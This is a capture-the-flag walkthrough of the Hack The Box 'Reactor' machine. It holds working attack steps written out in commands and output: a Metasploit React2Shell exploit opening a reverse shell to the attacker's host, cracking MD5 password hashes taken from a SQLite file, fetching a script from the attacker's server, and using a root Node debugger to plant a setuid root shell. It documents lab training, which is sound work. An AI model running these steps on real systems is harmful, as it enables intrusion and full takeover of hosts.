---
title: "Hack The Box Machine Season 11 - Reactor - Easy - Linux"
date: 2026-09-09 03:18:09 +0700
categories: [hack-the-box, machine]
tags: [ctf-challenges, htb, lab, season-11]
render_with_liquid: false
---

Difficulty: Easy - Linux

Start machine and scanning for opening port, identify that an web is opening at port 3000

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-da0d764b5c0817cdd763a70e38a99cb8.png)

```bash
┌──(nhannha㉿conmeo)-[~]
└─$ sudo nmap 10.129.12.198 -A -T4
[sudo] password for nhannha:
Starting Nmap 7.95 ( https://nmap.org ) at 2026-07-26 10:03 EDT
Nmap scan report for 10.129.12.198
Host is up (0.60s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 ce:fd:0d:82:c0:23:ed:6e:4b:ea:13:fa:4f:ea:ef:b7 (ECDSA)
|_  256 f8:44:c6:46:58:7a:39:21:ef:16:44:e9:58:c2:f3:62 (ED25519)
3000/tcp open  ppp?
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.1 200 OK
|     Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch, Accept-Encoding
|     x-nextjs-cache: HIT
|     x-nextjs-prerender: 1
|     x-nextjs-stale-time: 4294967294
|     X-Powered-By: Next.js
|     Cache-Control: s-maxage=31536000,
|     ETag: "p02u6gnhufd8t"
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 17175
|     Date: Sun, 26 Jul 2026 14:03:13 GMT
|     Connection: close
|     <!DOCTYPE html><html lang="en"><head><meta charSet="utf-8"/><meta name="viewport" content="width=device-width, initial-scale=1"/><link rel="stylesheet" href="/_next/static/css/414e1be982bc8557.css" data-precedence="next"/><link rel="preload" as="script" fetchPriority="low" href="/_next/static/chunks/webpack-db0a529a99835594.js"/><script src="/_next/static/chunks/4bd1b696-80bcaf75e1b4285e.js" async=""></script><script src="/_next/static/chunks/517-d083b552e04dead1.js" async=""></script><script s
|   HTTPOptions:
|     HTTP/1.1 400 Bad Request
|     vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch
|     Allow: GET
|     Allow: HEAD
|     Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
|     Date: Sun, 26 Jul 2026 14:03:17 GMT
|     Connection: close
|   Help, NCP, RPCCheck:
|     HTTP/1.1 400 Bad Request
|     Connection: close
|   RTSPRequest:
|     HTTP/1.1 400 Bad Request
|     vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch
|     Allow: GET
|     Allow: HEAD
|     Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
|     Date: Sun, 26 Jul 2026 14:03:18 GMT
|_    Connection: close
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3000-TCP:V=7.95%I=7%D=7/26%Time=6A6613B3%P=x86_64-pc-linux-gnu%r(Ge
SF:tRequest,44A8,"HTTP/1\.1\x20200\x20OK\r\nVary:\x20RSC,\x20Next-Router-S
SF:tate-Tree,\x20Next-Router-Prefetch,\x20Next-Router-Segment-Prefetch,\x2
SF:0Accept-Encoding\r\nx-nextjs-cache:\x20HIT\r\nx-nextjs-prerender:\x201\
SF:r\nx-nextjs-stale-time:\x204294967294\r\nX-Powered-By:\x20Next\.js\r\nC
SF:ache-Control:\x20s-maxage=31536000,\x20\r\nETag:\x20\"p02u6gnhufd8t\"\r
SF:\nContent-Type:\x20text/html;\x20charset=utf-8\r\nContent-Length:\x2017
SF:175\r\nDate:\x20Sun,\x2026\x20Jul\x202026\x2014:03:13\x20GMT\r\nConnect
SF:ion:\x20close\r\n\r\n<!DOCTYPE\x20html><html\x20lang=\"en\"><head><meta
SF:\x20charSet=\"utf-8\"/><meta\x20name=\"viewport\"\x20content=\"width=de
SF:vice-width,\x20initial-scale=1\"/><link\x20rel=\"stylesheet\"\x20href=\
SF:"/_next/static/css/414e1be982bc8557\.css\"\x20data-precedence=\"next\"/
SF:><link\x20rel=\"preload\"\x20as=\"script\"\x20fetchPriority=\"low\"\x20
SF:href=\"/_next/static/chunks/webpack-db0a529a99835594\.js\"/><script\x20
SF:src=\"/_next/static/chunks/4bd1b696-80bcaf75e1b4285e\.js\"\x20async=\"\
SF:"></script><script\x20src=\"/_next/static/chunks/517-d083b552e04dead1\.
SF:js\"\x20async=\"\"></script><script\x20s")%r(Help,2F,"HTTP/1\.1\x20400\
SF:x20Bad\x20Request\r\nConnection:\x20close\r\n\r\n")%r(NCP,2F,"HTTP/1\.1
SF:\x20400\x20Bad\x20Request\r\nConnection:\x20close\r\n\r\n")%r(HTTPOptio
SF:ns,10C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nvary:\x20RSC,\x20Next-Rou
SF:ter-State-Tree,\x20Next-Router-Prefetch,\x20Next-Router-Segment-Prefetc
SF:h\r\nAllow:\x20GET\r\nAllow:\x20HEAD\r\nCache-Control:\x20private,\x20n
SF:o-cache,\x20no-store,\x20max-age=0,\x20must-revalidate\r\nDate:\x20Sun,
SF:\x2026\x20Jul\x202026\x2014:03:17\x20GMT\r\nConnection:\x20close\r\n\r\
SF:n")%r(RTSPRequest,10C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nvary:\x20R
SF:SC,\x20Next-Router-State-Tree,\x20Next-Router-Prefetch,\x20Next-Router-
SF:Segment-Prefetch\r\nAllow:\x20GET\r\nAllow:\x20HEAD\r\nCache-Control:\x
SF:20private,\x20no-cache,\x20no-store,\x20max-age=0,\x20must-revalidate\r
SF:\nDate:\x20Sun,\x2026\x20Jul\x202026\x2014:03:18\x20GMT\r\nConnection:\
SF:x20close\r\n\r\n")%r(RPCCheck,2F,"HTTP/1\.1\x20400\x20Bad\x20Request\r\
SF:nConnection:\x20close\r\n\r\n");
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 8080/tcp)
HOP RTT       ADDRESS
1   382.83 ms 10.10.16.1
2   630.51 ms 10.129.12.198

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 88.46 seconds
```

Checking by whatweb, identify that the web using next.js

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-03fb1fbd772a3787697203278bf5d4bd.png)

```bash
┌──(nhannha㉿conmeo)-[~]
└─$ whatweb 10.129.12.198:3000
http://10.129.12.198:3000 [200 OK] Country[RESERVED][ZZ], HTML5, IP[10.129.12.198], Script, Title[ReactorWatch | Core Monitoring System], UncommonHeaders[x-nextjs-cache,x-nextjs-prerender,x-nextjs-stale-time], X-Powered-By[Next.js]
```

Checking by wappalyzer, i identify that, the web may use next.js in version 15.0.3

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-b0bacebdfaeec9b80f1ae8828795119b.png)

Searching for this version vulnerability, found that it is vulnerable to a critical CVE: CVE-2025-55182, so i use metasploit to exploit it

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-b984e35a0afdda7556b88195af849df2.png)

```bash
msf > search CVE-2025-55182

Matching Modules
================

   #  Name                                                      Disclosure Date  Rank       Check  Description
   -  ----                                                      ---------------  ----       -----  -----------
   0  exploit/multi/http/react2shell_unauth_rce_cve_2025_55182  2025-12-03       excellent  Yes    Unauthenticated RCE in React Server Components (React2Shell)
   1    \_ target: Next.js - Unix Command                       .                .          .      .
   2    \_ target: Next.js - Windows Command                    .                .          .      .
   3    \_ target: Waku - Unix Command                          .                .          .      .
   4    \_ target: Waku - Windows Command                       .                .          .      .


Interact with a module by name or index. For example info 4, use 4 or use exploit/multi/http/react2shell_unauth_rce_cve_2025_55182
After interacting with a module you can manually set a TARGET with set TARGET 'Waku - Windows Command'

msf > set RHOSTS 10.129.12.198
RHOSTS => 10.129.12.198
msf > set LHOSTS 10.10.17.79
LHOSTS => 10.10.17.79
msf > set RPORT 3000
RPORT => 3000
msf > run
[-] Unknown command: run. Run the help command for more details.
msf > use 0
[*] Using configured payload cmd/unix/reverse_nodejs
msf exploit(multi/http/react2shell_unauth_rce_cve_2025_55182) > set RHOSTS 10.129.12.198
RHOSTS => 10.129.12.198
msf exploit(multi/http/react2shell_unauth_rce_cve_2025_55182) > set RPORT 3000
RPORT => 3000
msf exploit(multi/http/react2shell_unauth_rce_cve_2025_55182) > set LHOSTS 10.10.17.79
[!] Unknown datastore option: LHOSTS. Did you mean RHOSTS?
LHOSTS => 10.10.17.79
msf exploit(multi/http/react2shell_unauth_rce_cve_2025_55182) > set LHOST 10.10.17.79
LHOST => 10.10.17.79
msf exploit(multi/http/react2shell_unauth_rce_cve_2025_55182) > show options

Module options (exploit/multi/http/react2shell_unauth_rce_cve_2025_55182):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]. Supported proxies: socks5h, sapni, http, socks4, socks5
   RHOSTS     10.129.12.198    yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT      3000             yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing connections
   TARGETURI  /                yes       Path to the React App
   VHOST                       no        HTTP server virtual host


Payload options (cmd/unix/reverse_nodejs):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  10.10.17.79      yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Next.js - Unix Command



View the full module info with the info, or info -d command.

msf exploit(multi/http/react2shell_unauth_rce_cve_2025_55182) > run
[*] Started reverse TCP handler on 10.10.17.79:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable.
[*] Command shell session 1 opened (10.10.17.79:4444 -> 10.129.12.198:58592) at 2026-07-26 10:15:51 -0400

id
uid=999(node) gid=988(node) groups=988(node)
which python3
/usr/bin/python3
python3 -c 'import pty;pty.spawn("/bin/bash")'
node@reactor:/opt/reactor-app$ id
id
uid=999(node) gid=988(node) groups=988(node)
node@reactor:/opt/reactor-app$
```

List the current directory, i found that a reactor.db files. Whent check the file format by 'file' command i identify that it is a sqllite database. Then, i check for sqlite3 tools if it is installed in the target. After that using sqlite3 tools to connect to the database file

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-9e819021af41f67b412a91921a5345a1.png)

```bash
node@reactor:/opt/reactor-app$ ls
ls
app  next.config.js  node_modules  package.json  package-lock.json  reactor.db
node@reactor:/opt/reactor-app$ file reactor.db
file reactor.db
reactor.db: SQLite 3.x database, last written using SQLite version 3045001, file counter 7, database pages 3, cookie 0x2, schema 4, UTF-8, version-valid-for 7
node@reactor:/opt/reactor-app$ which sqlite3
which sqlite3
/usr/bin/sqlite3
node@reactor:/opt/reactor-app$ sqlite3 reactor.db
sqlite3 reactor.db
SQLite version 3.45.1 2024-01-30 16:01:20
Enter ".help" for usage hints.
sqlite>
```

Check for tables that existed in the database, found an interesting table: users. Access it and found user's hash.

```sqlite
node@reactor:/opt/reactor-app$ sqlite3 reactor.db
sqlite3 reactor.db
SQLite version 3.45.1 2024-01-30 16:01:20
Enter ".help" for usage hints.
sqlite> .tables
.tables
sensor_logs  users
sqlite> .schema usesrs
.schema usesrs
sqlite> .schema users
.schema users
CREATE TABLE users (
    id INTEGER PRIMARY KEY,
    username TEXT NOT NULL,
    password_hash TEXT NOT NULL,
    role TEXT NOT NULL,
    email TEXT
);
sqlite> select * from users
select * from users
   ...> ;
;
1|admin|a203b22191d744a4e70ada5c101b17b8|administrator|admin@reactor.htb
2|engineer|39d97110eafe2a9a68639812cd271e8e|operator|engineer@reactor.htb
sqlite>
```

Checking the hash type and then cracking it, found that the password of user engineer is reactor1.

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-3e82de7f1d4d0f09612bbfad78a78f17.png)

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-070691e4f23518cc4bfe0b2db89620b8.png)

```bash
┌──(nhannha㉿conmeo)-[~]
└─$ hash-identifier 39d97110eafe2a9a68639812cd271e8e
   #########################################################################
   #     __  __                     __           ______    _____           #
   #    /\ \/\ \                   /\ \         /\__  _\  /\  _ `\         #
   #    \ \ \_\ \     __      ____ \ \ \___     \/_/\ \/  \ \ \/\ \        #
   #     \ \  _  \  /'__`\   / ,__\ \ \  _ `\      \ \ \   \ \ \ \ \       #
   #      \ \ \ \ \/\ \_\ \_/\__, `\ \ \ \ \ \      \_\ \__ \ \ \_\ \      #
   #       \ \_\ \_\ \___ \_\/\____/  \ \_\ \_\     /\_____\ \ \____/      #
   #        \/_/\/_/\/__/\/_/\/___/    \/_/\/_/     \/_____/  \/___/  v1.2 #
   #                                                             By Zion3R #
   #                                                    www.Blackploit.com #
   #                                                   Root@Blackploit.com #
   #########################################################################
--------------------------------------------------

Possible Hashs:
[+] MD5
[+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username)))

Least Possible Hashs:
[+] RAdmin v2.x
[+] NTLM
[+] MD4
[+] MD2
[+] MD5(HMAC)
[+] MD4(HMAC)
[+] MD2(HMAC)
[+] MD5(HMAC(Wordpress))
[+] Haval-128
[+] Haval-128(HMAC)
[+] RipeMD-128
[+] RipeMD-128(HMAC)
[+] SNEFRU-128
[+] SNEFRU-128(HMAC)
[+] Tiger-128
[+] Tiger-128(HMAC)
[+] md5($pass.$salt)
[+] md5($salt.$pass)
[+] md5($salt.$pass.$salt)
[+] md5($salt.$pass.$username)
[+] md5($salt.md5($pass))
[+] md5($salt.md5($pass))
[+] md5($salt.md5($pass.$salt))
[+] md5($salt.md5($pass.$salt))
[+] md5($salt.md5($salt.$pass))
[+] md5($salt.md5(md5($pass).$salt))
[+] md5($username.0.$pass)
[+] md5($username.LF.$pass)
[+] md5($username.md5($pass).$salt)
[+] md5(md5($pass))
[+] md5(md5($pass).$salt)
[+] md5(md5($pass).md5($salt))
[+] md5(md5($salt).$pass)
[+] md5(md5($salt).md5($pass))
[+] md5(md5($username.$pass).$salt)
[+] md5(md5(md5($pass)))
[+] md5(md5(md5(md5($pass))))
[+] md5(md5(md5(md5(md5($pass)))))
[+] md5(sha1($pass))
[+] md5(sha1(md5($pass)))
[+] md5(sha1(md5(sha1($pass))))
[+] md5(strtoupper(md5($pass)))
--------------------------------------------------
 HASH:

```

```crackstation
|Hash|Type|Result|
|---|---|---|
|a203b22191d744a4e70ada5c101b17b8|Unknown|Not found.|
|39d97110eafe2a9a68639812cd271e8e|md5|reactor1|
```

Check for user that existed on the target, and confirm that we allowed to access to the engineer account using gleaned password reactor1

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-3702f22746540fb83fa9d5e5df032492.png)

```bash
node@reactor:/opt/reactor-app$ ls /home
ls /home
engineer  node
node@reactor:/opt/reactor-app$ cat /etc/passwd
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:101:102::/nonexistent:/usr/sbin/nologin
systemd-resolve:x:992:992:systemd Resolver:/:/usr/sbin/nologin
pollinate:x:102:1::/var/cache/pollinate:/bin/false
polkitd:x:991:991:User for polkitd:/:/usr/sbin/nologin
syslog:x:103:104::/nonexistent:/usr/sbin/nologin
uuidd:x:104:105::/run/uuidd:/usr/sbin/nologin
tcpdump:x:105:107::/nonexistent:/usr/sbin/nologin
tss:x:106:108:TPM software stack,,,:/var/lib/tpm:/bin/false
landscape:x:107:109::/var/lib/landscape:/usr/sbin/nologin
fwupd-refresh:x:989:989:Firmware update daemon:/var/lib/fwupd:/usr/sbin/nologin
usbmux:x:108:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
engineer:x:1000:1000:engineer:/home/engineer:/bin/bash
node:x:999:988::/home/node:/usr/sbin/nologin
_laurel:x:996:987::/var/log/laurel:/bin/false
node@reactor:/opt/reactor-app$ su engineer
su engineer
Password: reactor1

engineer@reactor:/opt/reactor-app$ id
id
uid=1000(engineer) gid=1000(engineer) groups=1000(engineer),4(adm),24(cdrom),30(dip),46(plugdev),101(lxd)
engineer@reactor:/opt/reactor-app$
```

Try to connecting to the target with gleaned credentials by ssh and archived user's flag

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-065abf35ee6e6d09218c7748fbd321ab.png)

```bash
engineer@reactor:/opt/reactor-app$ id
id
uid=1000(engineer) gid=1000(engineer) groups=1000(engineer),4(adm),24(cdrom),30(dip),46(plugdev),101(lxd)
engineer@reactor:/opt/reactor-app$ exit
exit
exit
node@reactor:/opt/reactor-app$ exit
exit
exit
exit
[*] 10.129.12.198 - Command shell session 1 closed.
msf exploit(multi/http/react2shell_unauth_rce_cve_2025_55182) > quit

┌──(nhannha㉿conmeo)-[~]
└─$ ssh engineer@10.129.12.198
The authenticity of host '10.129.12.198 (10.129.12.198)' can't be established.
ED25519 key fingerprint is SHA256:9v9mCPC4gn2EN/IbKKwhV8KZoNVTsVPorFhlTkNByPM.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.12.198' (ED25519) to the list of known hosts.
engineer@10.129.12.198's password:
Permission denied, please try again.
engineer@10.129.12.198's password:
 ____  _____    _    ____ _____ ___  ____
|  _ \| ____|  / \  / ___|_   _/ _ \|  _ \
| |_) |  _|   / _ \| |     | || | | | |_) |
|  _ <| |___ / ___ \ |___  | || |_| |  _ <
|_| \_\_____/_/   \_\____| |_| \___/|_| \_\

    ReactorWatch Core Monitoring System
    Nuclear Dynamics Corp. - Site 7

    AUTHORIZED PERSONNEL ONLY
Last login: Sun Jul 26 14:40:16 2026 from 10.10.17.79
engineer@reactor:~$ id
uid=1000(engineer) gid=1000(engineer) groups=1000(engineer),4(adm),24(cdrom),30(dip),46(plugdev),101(lxd)
engineer@reactor:~$
engineer@reactor:~$ cat user.txt
c852fef1b32e114d5ed5d313480ec7a7
engineer@reactor:~$
```

Transfer the script check for interesting privesc in linux to the target and running it, found an interesting application running with root privilege.

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-1d3a56c462c247e8eeade8e521ea665c.png)

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-6da31104f5a437806ec9f1fe92fdbd11.png)

```bash
engineer@reactor:~$ wget http://10.10.17.79:8881/lse.sh
--2026-07-26 14:45:37--  http://10.10.17.79:8881/lse.sh
Connecting to 10.10.17.79:8881... connected.
HTTP request sent, awaiting response... 200 OK
Length: 48875 (48K) [text/x-sh]
Saving to: ‘lse.sh’

lse.sh                                     100%[========================================================================================>]  47.73K  75.7KB/s    in 0.6s

2026-07-26 14:45:38 (75.7 KB/s) - ‘lse.sh’ saved [48875/48875]

engineer@reactor:~$ ls
lse.sh  user.txt
engineer@reactor:~$ cat user.txt
c852fef1b32e114d5ed5d313480ec7a7
engineer@reactor:~$ chmod lse.sh
chmod: missing operand after ‘lse.sh’
Try 'chmod --help' for more information.
engineer@reactor:~$ chmod +x lse.sh
engineer@reactor:~$ ./lse -l1
-bash: ./lse: No such file or directory
engineer@reactor:~$ ./lse.sh -l1
---
If you know the current user password, write it here to check sudo privileges: reactor1
---

 LSE Version: 4.14nw

        User: engineer
     User ID: 1000
    Password: ******
        Home: /home/engineer
        Path: /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
       umask: 0002

    Hostname: reactor
       Linux: 6.8.0-117-generic
Distribution: Ubuntu 24.04.4 LTS
Architecture: x86_64

<SNIP>

================================================================( network )=====
[*] net000 Services listening only on localhost............................ yes!
---
tcp   LISTEN 0      511        127.0.0.1:9229      0.0.0.0:*
---
[!] net010 Can we sniff traffic with tcpdump?.............................. nope
[i] net500 NIC and IP information.......................................... skip
[i] net510 Routing table................................................... skip
[i] net520 ARP table....................................................... skip
[i] net530 Nameservers..................................................... skip
[i] net540 Systemd Nameservers............................................. skip
[i] net550 Listening TCP................................................... skip
[i] net560 Listening UDP................................................... skip

<SNIP>

---
START      PID     USER COMMAND
14:02      936     root /usr/sbin/ModemManager
14:02      837     root /usr/libexec/udisks2/udisksd
14:02      836     root /usr/lib/systemd/systemd-logind
14:02      727     root dhclient -1 -4 -v -i -pf /run/dhclient.eth0.pid -lf /var/lib/dhcp/dhclient.eth0.leases -I -df /var/lib/dhcp/dhclient6.eth0.leases eth0
14:02      723     root /usr/bin/vmtoolsd
14:02      719     root /usr/bin/VGAuthService
14:02      618     root /sbin/auditd
14:02      461     root /usr/lib/systemd/systemd-udevd
14:02      404     root /usr/lib/systemd/systemd-journald
14:02        1     root /sbin/init
14:02     1425     root /sbin/agetty -o -p -- \u --noclear - linux
14:02     1416     root /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
14:02     1413     root /usr/sbin/cron -f -P
---
[*] pro030 Processes running by non-root users with shell.................. yes!
---

<SNIP>

[i] pro500 Running processes............................................... skip
[i] pro510 Running process binaries and permissions........................ skip
===================================================================( CVEs )=====
  In order to test for CVEs, download lse.sh from the GitHub releases page.
  Alternatively, build lse_cve.sh using tools/package_cvs_into_lse.sh from the
 repository.
==================================( FINISHED )==================================
engineer@reactor:~$
```

Checking for the application and get the root flag

![](/assets/img/hack-the-box-machine-season-11-reactor-easy-linux/hack-the-box-machine-season-11-reactor-easy-linux-c63c3f0b2ac2846a73c56bd1c342296c.png)

```bash
engineer@reactor:~$ curl http://127.0.0.1:9229/json/list
[ {
  "description": "node.js instance",
  "devtoolsFrontendUrl": "devtools://devtools/bundled/js_app.html?experiments=true&v8only=true&ws=127.0.0.1:9229/e6668da0-fcb3-4346-b78f-cc227c656824",
  "devtoolsFrontendUrlCompat": "devtools://devtools/bundled/inspector.html?experiments=true&v8only=true&ws=127.0.0.1:9229/e6668da0-fcb3-4346-b78f-cc227c656824",
  "faviconUrl": "https://nodejs.org/static/images/favicons/favicon.ico",
  "id": "e6668da0-fcb3-4346-b78f-cc227c656824",
  "title": "/opt/uptime-monitor/worker.js",
  "type": "node",
  "url": "file:///opt/uptime-monitor/worker.js",
  "webSocketDebuggerUrl": "ws://127.0.0.1:9229/e6668da0-fcb3-4346-b78f-cc227c656824"
} ]

engineer@reactor:~$ node inspect 127.0.0.1:9229
connecting to 127.0.0.1:9229 ... ok
debug> repl
Press Ctrl+C to leave debug repl
> process.getuid()
0
> child_process.execSync('id')
ReferenceError: child_process is not defined
    at <anonymous>:1:1
> process.mainModule.require('child_process').execSync('id').toString()
'uid=0(root) gid=0(root) groups=0(root)\n'
> process.mainModule.require('child_process').execSync('cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4755 /tmp/rootbash')
Uint8Array(0)
>
engineer@reactor:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1000(engineer) gid=1000(engineer) euid=0(root) groups=1000(engineer),4(adm),24(cdrom),30(dip),46(plugdev),101(lxd)
rootbash-5.2# cat root/root.txt
cat: root/root.txt: No such file or directory
rootbash-5.2# cat /root/root.txt
6eb51f590f6ccffd5f749703ed9cada7
rootbash-5.2#
```
